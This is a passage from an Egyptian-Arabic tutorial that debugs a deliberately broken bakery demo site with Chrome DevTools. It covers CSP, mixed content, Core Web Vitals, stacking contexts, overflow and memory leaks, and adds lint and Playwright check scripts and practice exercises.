- CSP على كل HTML: [[script-src 'self']] (زي موقع حقيقي حد حط فيه CSP قبل كده).
- بورت [[8099]]: لوج الطلبات، تشوفه بـ [[curl -s localhost:8099]].

~~~html site/broken/index.html
<!doctype html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>مخبز السنبلة</title>
<link rel="stylesheet" href="/broken/style.css">
<link rel="stylesheet" href="/slow/fonts.css">
</head>
<body>
<header class="top">مخبز السنبلة <button id="cart">السلة (0)</button></header>
<main class="wrap">
  <img class="hero" src="/slow/img/hero.png" loading="lazy" alt="عيش طازة">
  <h1>عيش بلدي طازة كل يوم</h1>
  <div class="promo">خصم ٢٠٪ على الكرواسون لحد الخميس</div>
  <section class="cards">
    <article class="card"><img src="/img/card.jpg" alt="كرواسون"><h2>كرواسون</h2><button class="add">ضيف للسلة</button> <button class="more">التفاصيل</button></article>
    <article class="card"><img src="/img/card.jpg" alt="عيش فينو"><h2>عيش فينو</h2><button class="add">ضيف للسلة</button> <button class="more">التفاصيل</button></article>
    <div id="modal" class="modal" hidden><div class="box"><p id="modal-text"></p><button id="close">اقفل</button></div></div>
  </section>
  <p id="stock">المخزون: بيتحمّل...</p>
</main>
<script>window.analyticsReady = true; document.getElementById('cart').dataset.ready = 'yes';</script>
<script src="/broken/app.js"></script>
</body>
</html>
~~~

~~~css site/broken/style.css
body { margin: 0; font-family: "Brand", sans-serif; }
.top { position: sticky; top: 0; z-index: 100; background: #5a2e12; color: #fff; padding: 12px 16px; display: flex; justify-content: space-between; }
.wrap { padding: 0 16px; }
.hero { width: 100%; display: block; }
.promo { width: 106vw; background: #f3d9a4; padding: 8px; }
.cards { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 16px; transform: translateY(0); transition: transform .3s; }
.card img { width: 100%; display: block; }
.modal { position: fixed; inset: 0; z-index: 9999; background: rgba(0,0,0,.6); display: grid; place-items: center; }
.modal[hidden] { display: none; }
.box { background: #fff; padding: 24px; border-radius: 8px; }
.gallery { display: grid; grid-template-columns: repeat(5, 60px); gap: 4px; } .gallery img { width: 60px; height: 45px; object-fit: cover; }
~~~

~~~text site/fonts.css (بيتجاب من /slow/fonts.css)
@font-face { font-family: "Brand"; src: url("/slow/fonts/brand.ttf") format("truetype"); }
~~~

~~~javascript site/broken/app.js
let count = 0;
const cart = document.getElementById("cart");
document.querySelectorAll(".add").forEach(b => b.addEventListener("click", () => {
  const end = performance.now() + 300;          // «بنحسب العروض»: شغل تقيل على الـ main thread
  while (performance.now() < end) {}
  cart.textContent = "السلة (" + (++count) + ")";
}));
const modal = document.getElementById("modal");
document.querySelectorAll(".more").forEach(b => b.addEventListener("click", () => {
  const panel = document.createElement("div");
  panel.className = "gallery";
  panel.innerHTML = '<img src="/img/card.jpg" alt="">'.repeat(20);
  const history = Array.from({ length: 20000 }, (_, i) => ({ i, at: Date.now() }));
  window.addEventListener("resize", () => { panel.style.width = innerWidth + "px"; history.length; });
  modal.querySelector(".box").prepend(panel);
  document.getElementById("modal-text").textContent = b.parentElement.querySelector("h2").textContent;
  modal.hidden = false;
}));
document.getElementById("close").addEventListener("click", () => {
  modal.querySelector(".gallery").remove();
  modal.hidden = true;
});
fetch("http://cdn.test:8080/stock.json").then(r => r.json())
  .then(s => { document.getElementById("stock").textContent = "المخزون: " + s.bread + " رغيف"; })
  .catch(e => { document.getElementById("stock").textContent = "المخزون: مش متاح"; console.error("stock failed:", e.message); });
~~~

حاول متقراش الكود ده تدوّر على الأخطاء. اقفله وابدأ من الشكاوى.

---

## الخطوة ١: الشكاوى

«الموقع بيفتح أبيض شوية. الصورة بتيجي متأخرة والكلام بيتنطط لتحت. لما أدوس "ضيف للسلة" بيعلّق لحظة. "التفاصيل" بيطلع تحت الـ menu ومش مغطّي الصفحة. على الموبايل الصفحة بتتحرك يمين وشمال. المخزون دايمًا "مش متاح". ولو قعدت أقلّب في التفاصيل شوية الصفحة بتتقل. وكمان الـ analytics مش بيسجّل حاجة.»

٨ شكاوى. ولسه مش عارفين هما كام سبب.

---

## الخطوة ٢: Console الأول

افتح DevTools قبل الريفريش (عشان يسجّل من الأول)، و [[Ctrl+Shift+R]]:

~~~text Console (Chrome 156)
Executing inline script violates the following Content Security Policy directive 'script-src 'self''. Either the 'unsafe-inline' keyword, a hash ('sha256-RZYJwEqN2iYwf5JgH+L43xnxWmoc1SQljTLJBwopguI='), or a nonce ('nonce-...') is required to enable inline execution. The action has been blocked.
Mixed Content: The page at 'https://shop.test:8443/broken/' was loaded over HTTPS, but requested an insecure resource 'http://cdn.test:8080/stock.json'. This request has been blocked; the content must be served over HTTPS.
stock failed: Failed to fetch
Failed to load resource: the server responded with a status of 404 (Not Found)
~~~

| الرسالة | الشكوى اللي بتشرحها | الدرس |
|---|---|---|
| [[Executing inline script violates ... CSP]] | «الـ analytics مش بيسجّل»: السكربت الـ inline مااشتغلش أصلًا | «Content Security Policy» |
| [[Mixed Content ... has been blocked]] | «المخزون مش متاح» | «Mixed content و HTTPS» |
| [[stock failed: Failed to fetch]] | نتيجة للي فوقه، مش سبب جديد | «قراءة الأخطاء» |
| [[404]] | دوس عليها: [[/favicon.ico]]. مالهاش علاقة بأي شكوى | — |

شكوتين اتحلوا من غير ولا قياس. وخد بالك: [[Failed to fetch]] لوحده مكانش هيقولك السبب (نفس الرسالة لما النت قاطع أو CORS). السطر اللي **قبله** هو السبب.

---

## الخطوة ٣: Network

[[Ctrl+Shift+R]] و Network مفتوح:

~~~text الطلبات (Status و الملف و النوع)
200 /broken/            document
200 /broken/style.css   stylesheet
200 /broken/app.js      script
200 /img/card.jpg       image
200 /slow/fonts.css     stylesheet   ← ١٫٥ ثانية
200 /slow/img/hero.png  image        ← ١٫٨ ميجا
200 /slow/fonts/brand.ttf font
(failed) http://cdn.test:8080/stock.json   mixed-content
~~~

- [[fonts.css]] **stylesheet** في [[<head>]]: المتصفح مش بيرسم ولا حاجة لحد ما كل الـ CSS اللي في الـ head يوصل. ده تفسير «بيفتح أبيض شوية». والخط نفسه بيتطلب **بعد** ما الـ CSS ده يوصل (Initiator بتاعه [[fonts.css]])، فيتأخر أكتر.
- [[hero.png]]: ١٧٩٥ كيلو PNG لصورة فوتوغرافية. وفي Initiator/Timing هتلاقيه اتطلب متأخر (عليه [[loading="lazy"]]).
- [[stock.json]] أحمر: اتمنع (ده اللي Console قاله).

---

## الخطوة ٤: الأرقام

الصق سطور [[PerformanceObserver]] من درس «Core Web Vitals (LCP/INP)» في Snippet، وشغّله بعد الريفريش، ودوس «ضيف للسلة» مرة:

~~~text measure.mjs broken (نفس السطور، عرض 1366)
load(ms) 2379 paint {"first-paint":1584,"first-contentful-paint":1584}
LCP 2400 hero hero.png
CLS 0.4676 [[0.4676,2362,"cards,H1,promo"]]
INP 312 [["pointerdown",312,0],["pointerup",312,0],["click",312,300]]
~~~

- **FCP ١٥٨٤ms**: أول رسمة بعد ١٫٥ ثانية = وقت [[fonts.css]] بالظبط. ده «بيفتح أبيض».
- **LCP ٢٤٠٠ms** والعنصر [[hero hero.png]]: الصورة التقيلة.
- **CLS ٠٫٤٦٧٦** من shift واحد عند ٢٣٦٢ms، والعناصر [[cards]] و [[H1]] و [[promo]]: لما الصورة وصلت (من غير مقاس) زقت كل اللي تحتها. ده «الكلام بيتنطط».
- **INP ٣١٢ms** و processing الـ click [[300]]: الـ handler نفسه بياخد ٣٠٠ms. ده «بيعلّق لحظة».

تقيس تاني: LCP طلع ٢٥٧٢ في مرة تانية. خد أكتر من قياس.

---

## الخطوة ٥: Elements (الـ modal)

دوس «التفاصيل». الـ modal ظاهر جوه منطقة الكروت بس، والـ header فوقه. في Console:

~~~javascript Console
document.elementFromPoint(200, 20)                            // نقطة جوه الـ header
document.querySelector(".modal").getBoundingClientRect()
~~~

~~~text measure.mjs
modal open: element at header = top modal rect [16,132,1334,585] viewport 1366x768
~~~

النقطة دي رجّعت [[.top]] (الـ header) مش الـ modal، والـ modal مستطيل [[16,132,1334,585]] بدل الشاشة كلها. مع إن [[z-index: 9999]] و [[position: fixed; inset: 0]]!

اختار الـ modal في Elements واطلع لأهله واحد واحد، وفي Computed دوّر على [[transform]]: الـ [[section.cards]] عليه [[transform: translateY(0)]] (من حركة «تظهر وانت بتعمل scroll» حد زوّدها). [[transform]] بيعمل حاجتين:

1. **stacking context جديد:** الـ [[z-index: 9999]] بقى جوه الـ section بس. الـ section نفسه [[z-index: auto]] في نفس مستوى الصفحة، والـ header [[100]]، فالـ header فوق الـ section كله بكل اللي جواه.
2. **containing block للـ fixed:** [[position: fixed]] بقى بالنسبة للـ section مش الشاشة، عشان كده الـ modal أخد مقاس الـ section.

---

## الخطوة ٦: Device Toolbar (الموبايل)

[[Ctrl+Shift+M]]، عرض 360:

~~~text measure.mjs + snippets
360px: scrollWidth 414 clientWidth 360
snippet A (scrollWidth>clientWidth): ["html","body","main.wrap"]
snippet B (rect wider than viewport): ["div.promo -54..344"]
~~~

- الصفحة أعرض من الشاشة بـ ٥٤px.
- السطر المشهور (A) طلّع **الأهالي** بس.
- سطر [[getBoundingClientRect]] (B) طلّع المتسبب: [[div.promo]] من [[-54]] لـ [[344]]: طالع من الشمال لأن الصفحة RTL. وفي Computed: [[width: 381.6px]] = [[106vw]].

---

## الخطوة ٧: Memory (بيتقل مع الوقت)

Performance monitor، وافتح واقفل «التفاصيل» ٣٠ مرة:

~~~text measure.mjs
heap before {"heapMB":2.24,"nodes":97,"listeners":19} after 30 opens {"heapMB":22.96,"nodes":727,"listeners":49}
detached in snapshot: [["<div class=\"gallery\">",31]]
~~~

+٦٣٠ node و +٣٠ listener و ١٠ أضعاف الـ heap. snapshot ثم Comparison ثم [[Detached]] ثم Retainers: [[resize]] listener على [[window]] بيتسجّل مع كل فتحة. (التفاصيل في درس «Memory و heap snapshot».)

---

## الخلاصة قبل التصليح: ٨ شكاوى = ٨ أسباب

| الشكوى | السبب | الأداة اللي كشفته |
|---|---|---|
| أبيض في الأول | [[fonts.css]] بطيء في [[<head>]] | Network + FCP |
| الصورة متأخرة | PNG ١٫٨ ميجا و [[lazy]] | Network + LCP |
| بيتنطط | صورة من غير [[width]]/[[height]] | CLS + sources |
| الزرار بيعلّق | handler ٣٠٠ms | INP + processing |
| الـ modal تحت الـ menu | [[transform]] على الأب | Elements + Computed |
| سكرول جانبي | [[width: 106vw]] | Device Toolbar + Console |
| المخزون مش متاح | [[http://]] من صفحة https | Console |
| الـ analytics | سكربت inline ضد CSP | Console |
| بيتقل مع الوقت | listener مش بيتشال | Memory |

(٩ صفوف لـ ٨ أخطاء: «الصورة متأخرة» و «بيتنطط» نفس الصورة بس سببين مختلفين.)

---

## الخطوة ٨: التصليح، واحدة واحدة

كل تصليح لوحده، وبعده قيس. النسخة المتصلّحة كاملة في [[site/fixed/]]:

**١. CSP:** السكربت الـ inline اتنقل لملف [[/fixed/boot.js]]، و [[<script src="/fixed/boot.js"></script>]] مكانه. ([[script-src 'self']] بيسمح بيه، ومن غير ما نضعف السياسة.)

**٢. Mixed content:** [[fetch("/api/stock.json")]]: نسبي، على نفس الموقع الـ https.

**٣. الخط:** شيلنا [[<link href="/slow/fonts.css">]]، وحطينا الـ [[@font-face]] جوه [[style.css]] بـ [[font-display: swap]]، و [[<link rel="preload" href="/slow/fonts/brand.ttf" as="font" type="font/ttf" crossorigin>]] عشان يبدأ ينزل بدري.

**٤. صورة الـ hero:**

~~~html
<picture>
  <source srcset="/slow/img/hero.avif" type="image/avif">
  <source srcset="/slow/img/hero.webp" type="image/webp">
  <img class="hero" src="/slow/img/hero.jpg" width="1600" height="900" fetchpriority="high" alt="عيش طازة">
</picture>
~~~

و [[.hero { width: 100%; height: auto; }]]. (لسه على [[/slow/]] بنفس التأخير ٨٠٠ms، عشان المقارنة تبقى عادلة: اللي اتغيّر الحجم والأولوية والمقاس بس.) وصور الكروت: [[width="400" height="300" loading="lazy"]].

**٥. INP:** حدّث الزرار الأول، والشغل التقيل في [[setTimeout(..., 0)]] بعده.

**٦. z-index:** الـ modal اتنقل بره [[section.cards]] لآخر [[<body>]]، والأرقام بقت tokens: [[--z-header: 100; --z-modal: 200]] (مش [[9999]]: الرقم الكبير مكانش المشكلة).

**٧. Overflow:** شيلنا [[width: 106vw]] من [[.promo]] (عنصر block بياخد العرض المتاح لوحده). مش [[overflow-x: hidden]] على [[body]].

**٨. Leak:** [[AbortController]] و [[{ signal: ctrl.signal }]] على الـ listener، و [[ctrl.abort()]] في القفلة.

---

## الخطوة ٩: فحوصات تمنعها ترجع

### من غير متصفح: [[lint.mjs]]

~~~javascript lint.mjs
import fs from "node:fs";
import path from "node:path";

export function lint({ html, css, js }) {
  const issues = [];
  const imgs = [...html.matchAll(/<img\b[^>]*>/g)].map(m => m[0]);
  for (const t of imgs) if (!/\bwidth=/.test(t) || !/\bheight=/.test(t)) issues.push("CLS: img without width/height: " + t.slice(0, 45));
  if (imgs[0] && /loading="lazy"/.test(imgs[0])) issues.push("LCP: first image is lazy");
  if (/<script>\s*\S/.test(html)) issues.push("CSP: inline <script> (script-src 'self' blocks it)");
  for (const m of (html + css + js).matchAll(/["'(]http:\/\/[^"')\s]+/g)) issues.push("Mixed content: " + m[0].slice(1));
  if (/<link rel="stylesheet" href="[^"]*font/.test(html)) issues.push("Font: separate render-blocking font CSS");
  for (const m of css.matchAll(/@font-face\s*{[^}]*}/g)) if (!/font-display/.test(m[0])) issues.push("Font: @font-face without font-display");
  for (const m of css.matchAll(/width:\s*1\d\dvw/g)) issues.push("Overflow: " + m[0]);
  const adds = (js.match(/window\.addEventListener\(/g) || []).length;
  const removes = (js.match(/removeEventListener|signal:/g) || []).length;
  if (adds > removes) issues.push("Leak?: window.addEventListener x" + adds + " without remove/signal");
  return issues;
}

const dir = process.argv[2];
if (dir) {
  const read = f => fs.existsSync(path.join(dir, f)) ? fs.readFileSync(path.join(dir, f), "utf8") : "";
  const issues = lint({ html: read("index.html"), css: read("style.css"), js: read("app.js") });
  for (const i of issues) console.log(i);
  console.log(issues.length + " issue(s) in " + dir);
  process.exit(issues.length ? 1 : 0);
}
~~~

~~~text node lint.mjs site/broken ; node lint.mjs site/fixed
CLS: img without width/height: <img class="hero" src="/slow/img/hero.png" lo
CLS: img without width/height: <img src="/img/card.jpg" alt="كرواسون">
CLS: img without width/height: <img src="/img/card.jpg" alt="عيش فينو">
LCP: first image is lazy
CSP: inline <script> (script-src 'self' blocks it)
Mixed content: http://cdn.test:8080/stock.json
Font: separate render-blocking font CSS
Overflow: width: 106vw
Leak?: window.addEventListener x1 without remove/signal
9 issue(s) in site/broken
0 issue(s) in site/fixed
~~~

ده فحص بالأنماط (regex): سريع، ومش محتاج متصفح، بس مش بيفهم الـ z-index ولا الـ INP ولا أي حاجة بتحصل وقت التشغيل. عشان كده فيه التاني.

### بـ Chrome: [[check.mjs]]

~~~javascript check.mjs
import { chromium } from "playwright-core";
const v = process.argv[2] || "fixed";
const browser = await chromium.launch({ channel: "chrome", args: ["--host-resolver-rules=MAP *.test 127.0.0.1"] });
const ctx = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 1366, height: 768 } });
await ctx.addInitScript(() => {
  window.__m = { cls: 0, lcp: 0, inp: 0 };
  new PerformanceObserver(l => { for (const e of l.getEntries()) if (!e.hadRecentInput) __m.cls += e.value; }).observe({ type: "layout-shift", buffered: true });
  new PerformanceObserver(l => { __m.lcp = l.getEntries().at(-1).startTime; }).observe({ type: "largest-contentful-paint", buffered: true });
  new PerformanceObserver(l => { for (const e of l.getEntries()) if (e.interactionId) __m.inp = Math.max(__m.inp, e.duration); }).observe({ type: "event", buffered: true, durationThreshold: 16 });
});
const page = await ctx.newPage();
const cdp = await ctx.newCDPSession(page);
await cdp.send("Log.enable");
const problems = [];
cdp.on("Log.entryAdded", e => { if (e.entry.source === "security") problems.push(e.entry.text.slice(0, 60)); });
await page.goto("https://shop.test:8443/" + v + "/", { waitUntil: "load" });
await page.waitForTimeout(1500);
await page.click(".add"); await page.waitForTimeout(300);
await page.click(".more");
const onTop = await page.evaluate(() => document.elementFromPoint(200, 20).closest(".modal") !== null);
await page.click("#close");
const metric = async n => { await cdp.send("HeapProfiler.collectGarbage"); return (await cdp.send("Performance.getMetrics")).metrics.find(x => x.name === n).value; };
await cdp.send("Performance.enable");
const nodes0 = await metric("Nodes");
for (let i = 0; i < 30; i++) { await page.click(".more"); await page.click("#close"); }
const nodes1 = await metric("Nodes");
await page.setViewportSize({ width: 360, height: 740 }); await page.waitForTimeout(300);
const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
const m = await page.evaluate(() => __m);
const checks = [
  ["LCP <= 2500ms", m.lcp <= 2500, Math.round(m.lcp)],
  ["CLS <= 0.1", m.cls <= 0.1, m.cls.toFixed(4)],
  ["INP <= 200ms", m.inp <= 200, Math.round(m.inp)],
  ["no CSP / mixed content", problems.length === 0, problems.length],
  ["modal above header", onTop, onTop],
  ["no overflow at 360px", overflow === 0, overflow + "px"],
  ["no DOM leak (30 opens)", nodes1 - nodes0 === 0, "+" + (nodes1 - nodes0) + " nodes"],
];
for (const [name, ok, val] of checks) console.log((ok ? "PASS " : "FAIL ") + name.padEnd(24) + " " + val);
await browser.close();
process.exit(checks.every(c => c[1]) ? 0 : 1);
~~~

- [[addInitScript]]: السطور بتتحط **قبل** أي سكربت في الصفحة، فمفيش entry بيفوتنا.
- [[newCDPSession]]: اتصال DevTools Protocol بنفس الصفحة، زي ما DevTools بيعمل. [[Log.entryAdded]] بيجيب رسايل Console اللي المتصفح نفسه بيكتبها (CSP و Mixed Content مش [[console.log]]، فـ [[page.on("console")]] مش هيجيبهم كلهم).
- [[source === "security"]]: CSP و mixed content الاتنين نوعهم [[security]].
- [[HeapProfiler.collectGarbage]] قبل كل قراية: نفس زرار الزبالة في Memory.

~~~text node check.mjs broken ; node check.mjs fixed
FAIL LCP <= 2500ms            2572
FAIL CLS <= 0.1               0.4676
FAIL INP <= 200ms             312
FAIL no CSP / mixed content   2
FAIL modal above header       false
FAIL no overflow at 360px     54px
FAIL no DOM leak (30 opens)   +630 nodes
exit=1
PASS LCP <= 2500ms            1144
PASS CLS <= 0.1               0.0000
PASS INP <= 200ms             40
PASS no CSP / mixed content   0
PASS modal above header       true
PASS no overflow at 360px     0px
PASS no DOM leak (30 opens)   +0 nodes
exit=0
~~~

### و [[measure.mjs]]: نفس الكلام بالتفاصيل

نفس [[check.mjs]] بالظبط، بس بيطبع القيم نفسها (اللي في الخطوات ٤ لـ ٧) بدل PASS/FAIL. الجزء الوحيد الجديد فيه عدّ الـ detached من الـ heap snapshot:

~~~javascript measure.mjs (الجزء بتاع الـ snapshot)
let chunks = "";
cdp.on("HeapProfiler.addHeapSnapshotChunk", e => chunks += e.chunk);
await cdp.send("HeapProfiler.takeHeapSnapshot", { reportProgress: false });
const snap = JSON.parse(chunks), f = snap.snapshot.meta.node_fields, nf = f.length;
const di = f.indexOf("detachedness"), ni = f.indexOf("name"), counts = {};
for (let i = 0; i < snap.nodes.length; i += nf) if (snap.nodes[i + di] === 2) { const n = snap.strings[snap.nodes[i + ni]]; counts[n] = (counts[n] || 0) + 1; }
console.log("detached in snapshot:", JSON.stringify(Object.entries(counts)));
~~~

- الـ snapshot بيوصل حتت ([[addHeapSnapshotChunk]])، فبنجمعها نص واحد ونعمله [[JSON.parse]] (ده نفس ملف [[.heapsnapshot]] اللي Memory بيحفظه).
- [[nodes]] array أرقام مسطّحة: كل [[node_fields.length]] رقم = node واحد، و [[detachedness]] قيمته [[2]] = detached.

(الـ LCP بيتغيّر من تشغيل لتشغيل: ٢٤٠٠ و ٢٥٧٢ للمكسورة، و ٨٩٦ و ١١٤٤ للمتصلّحة. الحد ٢٥٠٠ بيعدّي أو يقع حسب الحظ في المكسورة، عشان كده في CI بتقيس ٣ مرات وتاخد الوسط.)

---

## قبل وبعد

| | قبل | بعد |
|---|---|---|
| FCP | ١٥٨٤ms | ١٩٦ms |
| LCP | ٢٤٠٠–٢٥٧٢ms ([[hero.png]]) | ٨٩٦–١١٤٤ms ([[hero.avif]]) |
| CLS | ٠٫٤٦٧٦ | ٠ |
| INP | ٣١٢ms | ٢٤–٤٠ms |
| أخطاء أمان في Console | ٢ | ٠ |
| الـ modal فوق الـ header | لأ | آه، ومغطّي الشاشة [[0,0,1366,768]] |
| العرض على ٣٦٠ | ٤١٤px | ٣٦٠px |
| بعد ٣٠ فتحة | +٦٣٠ node، والـ heap ٢٫٢٤ ← ٢٢٫٩٦ ميجا، و ٣١ detached | +٠ node، والـ heap ١٫٤٩ ← ١٫٦٠ ميجا، و ٠ detached |
| المخزون | «مش متاح» | «١٢ رغيف» |

### وعلى موبايل بطيء

نفس النسختين على عرض ٤١٢، و latency 150ms و ١٫٦ ميجابت تنزيل (قريب من Slow 4G)، و CPU أبطأ ٤ مرات:

~~~text
broken  load 15707ms  transferred 2661 KB  CLS 0.2214
fixed   load  5518ms  transferred  919 KB  CLS 0.0066
~~~

وحاجتين مكانوش باينين على الديسكتوب:

- **عنصر الـ LCP اتغيّر:** على ٤١٢ صورة الكارت ([[card.jpg]]، ١٠٨٣٠٠ بكسل مربع) بقت أكبر من الـ hero (اللي ارتفاعها أقل على الشاشة الضيقة)، فالـ LCP بقى الكارت. يعني «صورة الـ LCP» بتختلف حسب المقاس، فقيس على الاتنين.
- **الحاجة التقيلة الجاية الخط:** من الـ ٩١٩ كيلو اللي فاضلين، ٨٩٨ هما ملف الخط TTF. والـ [[swap]] عمل shift صغير ([[0.0066]]) لما الخط اتبدّل. الخطوة الجاية (من الـ docs، مااتعملتش هنا): حوّله WOFF2 واعمل subset للحروف العربي واللاتيني اللي بتستخدمها بس (أداة [[pyftsubset]] من fonttools)، وظبّط [[size-adjust]] في [[@font-face]] للخط الاحتياطي عشان الـ shift يبقى صفر.

---

## الأمان والأداء في المشروع نفسه

- الشهادة والـ [[--ignore-certificate-errors]] للمعمل بس. متستخدمش الـ profile ده للتصفح العادي.
- السيرفر على [[127.0.0.1]] بس، مش [[0.0.0.0]]: محدش على الشبكة يوصله.
- [[check.mjs]] بياخد حوالي ١٠ ثواني (٣٠ فتحة modal و GC). في CI شغّله على النسخة المبنية بعد الـ build.

---

## بعد ما يخلص

**يكبر إزاي:**

- **صفحات أكتر:** خلّي [[check.mjs]] ياخد لستة URLs (أو [[sitemap.xml]]) والفحوصات لكل صفحة.
- **أرقام اليوزرز الحقيقيين:** مكتبة [[web-vitals]] في الموقع بتبعت LCP و INP و CLS لـ endpoint عندك، وتحسب الـ p75 كل يوم (درس «Core Web Vitals (LCP/INP)»).
- **CI:** GitHub Actions بيشغّل [[lint.mjs]] على كل push و [[check.mjs]] بعد النشر على staging، والـ job يقع لو أي FAIL.
- **تقرير HTML** بالأرقام قبل وبعد وصور الشاشة على ٣ مقاسات (درس «playwright screenshot»).

**بيتكلّف كام:** المعمل صفر (Node و Chrome على جهازك). لو حطيت [[check.mjs]] في GitHub Actions على ريبو عام: مجاني. ولو بتبيعه كخدمة «فحص موقع» لزباين: سيرفر صغير (VPS بحوالي ٥ دولار في الشهر) يكفي يشغّل Chrome headless لكام موقع في اليوم.

**خليه بتاعك:** خد موقع حقيقي عندك (أو موقع عملته قبل كده)، وطبّق نفس الخطوات من ١ لـ ٧ واكتب الجدول قبل وبعد. أو زوّد أخطاء جديدة للمعمل من درس «Elements» (sticky بايظ من [[overflow]] على الأب) و «Performance و Coverage» (أبيض قبل الـ dark mode)، وزوّد لكل واحد فحص في [[check.mjs]].

## الخلاصة

- الترتيب: Console، وبعدين Network، وبعدين الأرقام، وبعدين Elements و Device Toolbar و Memory.
- كل شكوى = رقم = عنصر أو سطر = تصليح = رقم جديد.
- صلّح واحدة واحدة وقيس بعد كل واحدة، وقيس أكتر من مرة وعلى أكتر من مقاس.
- [[lint.mjs]] بيمسك الأنماط بسرعة، و [[check.mjs]] بيمسك اللي بيحصل وقت التشغيل، والاتنين بيخرجوا بـ [[1]] في CI.`,
          sol: R`لو مشيت بالترتيب هتلاقي نفس الـ ٨ أسباب اللي في جدول «الخلاصة قبل التصليح»، والأرقام قريبة من دي (هتختلف شوية حسب جهازك): FCP حوالي ١٫٦ ثانية، و LCP حوالي ٢٫٤–٢٫٦ ثانية بعنصر [[img.hero]] و [[hero.png]]، و CLS حوالي [[0.47]] ومعاه [[cards]] و [[H1]] و [[promo]]، و INP حوالي ٣١٠ms و processing ٣٠٠ms، و [[elementFromPoint]] في الـ header بيرجّع الـ header، و [[scrollWidth]] على ٣٦٠ = [[414]]، و +٦٣٠ node بعد ٣٠ فتحة و ٣١ [[Detached <div class="gallery">]].

بعد التصليحات: FCP حوالي ٢٠٠ms، و LCP أقل من ١٫٢ ثانية بـ [[hero.avif]]، و CLS [[0]]، و INP أقل من ٥٠ms، وصفر رسايل أمان، والمخزون «١٢ رغيف»، و [[node check.mjs fixed]] بيطبع ٧ PASS ويخرج بـ [[0]]. ولو LCP المكسورة طلع عندك أقل من ٢٥٠٠ في مرة، فده التذبذب الطبيعي: الفحوصات التانية كلها FAIL برضه.`,
          flag: "term",
          practice: [
            { lvl: 'سريع', t: R`**مراجعة:** من غير ما تبص، اكتب الـ ٨ أخطاء، وجنب كل واحد الأداة اللي بتكشفه أسرع، والترتيب اللي بتمشي بيه في التشخيص وليه Console الأول.`, done: R`الـ ٨ صح، وكل واحد جنبه أداة (Console و Network و CLS/INP و Elements و Device Toolbar و Memory)، وكاتب إن Console بيقول الأمان بالنص من غير قياس.`, sol: R`| # | الخطأ | الأداة الأسرع |
|---|---|---|
| ١ | سكربت inline ضد CSP | Console |
| ٢ | Mixed content ([[http://]] من https) | Console |
| ٣ | [[fonts.css]] بطيء في [[<head>]] | Network و FCP |
| ٤ | صورة PNG كبيرة [[lazy]] ومن غير مقاس | Network و LCP و CLS |
| ٥ | handler بياخد 300ms | INP |
| ٦ | [[transform]] على أب الـ modal | Elements |
| ٧ | [[width: 106vw]] | Device Toolbar |
| ٨ | listener مش بيتشال | Memory |

**الترتيب:** Console، ثم Network، ثم الأرقام (CLS و INP و LCP)، ثم Elements، ثم Device Toolbar، ثم Memory.

**ليه Console الأول:** أخطاء الأمان بيقولها بالنص مع السبب، من غير قياس ولا أدوات. فبتخلص ٢ من ٨ في ثانية. والأخطاء الأمان بتغيّر سلوك الصفحة، فأرقامك بعدها بتبقى أدق.

الغلطة: تبدأ بـ Lighthouse أو Performance، وتصرف ساعة على رقم، والمشكلة رسالة حمرا في Console. وكمان تصلّح ٣ حاجات مع بعض، فمش هتعرف مين عمل إيه.

~~~text الناتج
8 أخطاء، كل واحد جنبه أداة، والترتيب من Console لأن الأمان مكتوب بالنص من غير قياس.
~~~` },
            { lvl: 'تطبيق', t: R`**ابني المعمل وشخّص:** ابني النسخة المكسورة من الشرح، وامشي على الخطوات ٢ لـ ٧ بإيدك في DevTools (مش بـ [[measure.mjs]])، واملى جدول الشكاوى والأسباب.`, done: R`جدولك فيه الـ ٨ أسباب، وكل واحد معاه رقم قسته انت (FCP و LCP و CLS و INP و scrollWidth و nodes)، وكلهم قريبين من أرقام الدرس.`, sol: R`1. ابني المعمل من الدرس: [[server.mjs]] و [[site/broken/]]، وافتح Chrome بالأمر اللي في المثال.
2. **Console:** اكتب الرسالتين. (٢)
3. **Network:** فلتر حسب الحجم، و [[fonts.css]] و [[hero.png]]، وعلّم عمود Time. (٣)
4. **الأرقام:** شغّل السطور التلاتة من درس «Core Web Vitals (LCP/INP)»، ودوس «ضيف للسلة». (٤)
5. **Elements:** افتح الـ modal، وادّور على [[transform]] في الأهالي. (٥)
6. **Device Toolbar:** عرض 360، وسطر [[getBoundingClientRect]]. (٦)
7. **Memory:** ٣٠ فتحة، و Collect garbage. (٧)

ابني الجدول وانت ماشي، مش في الآخر، وكل رقم قسته بإيدك: ده الفرق بين إنك تعرف الأداة وإنك تقرا نتيجة سكربت.

الغلطة: تعمل ريفريش و Disable cache مش متعلّم، فالأرقام تبقى من الكاش. وكل الملفات هنا [[no-store]] عشان كده. وصورة الـ hero لو أصغر، الأرقام هتتغيّر شوية.

الأرقام دي من المعمل بصورة [[hero.png]] 3.9 ميجا، والـ CDP بدل الضغط اليدوي. يدويًا هتطلع قريبة:

~~~text الناتج
الشكوى              السبب                         الرقم
أبيض في الأول       fonts.css بطيء                FCP 1580 ms
الصورة متأخرة       PNG كبيرة و lazy              LCP 2440 ms (hero.png)
بيتنطط              صورة من غير مقاس              CLS 0.4676
الزرار بيعلّق       handler 300ms                 INP 304 ms
modal تحت الـ menu  transform على الأب            modal above header: false
سكرول جانبي         width: 106vw                  54px زيادة على 360
المخزون مش متاح     http من صفحة https            2 رسايل أمان
الـ analytics       inline ضد CSP                 (ضمن الرسايل)
بيتقل مع الوقت      listener مش بيتشال            +630 nodes
~~~` },
            { lvl: 'تطبيق', t: R`**صلّح وقيس واحدة واحدة:** صلّح الأخطاء بالترتيب اللي في الخطوة ٨، وبعد كل تصليح شغّل [[check.mjs]] وسجّل أنهي FAIL بقى PASS.`, done: R`عندك ٨ صفوف (تصليح ← الفحص اللي اتغيّر)، وفي الآخر ٧ PASS و exit [[0]]، ومفيش تصليح «صلّح» فحص مالوش علاقة بيه.`, sol: R`~~~bash
node check.mjs wip; echo "exit $?"
~~~

خد نسخة من [[site/broken/]] وسمّيها [[site/wip/]]، وبدّل كل [[/broken/]] بـ [[/wip/]]. بعد كل تصليح من الخطوة ٨ شغّل الفحص، واكتب الصف.

كل تصليح لوحده يخلّيك تعرف إيه اللي غيّر إيه. لو غيّرت ٣ حاجات والفحص عدّى، مش هتعرف أنهي واحد كان لازم.

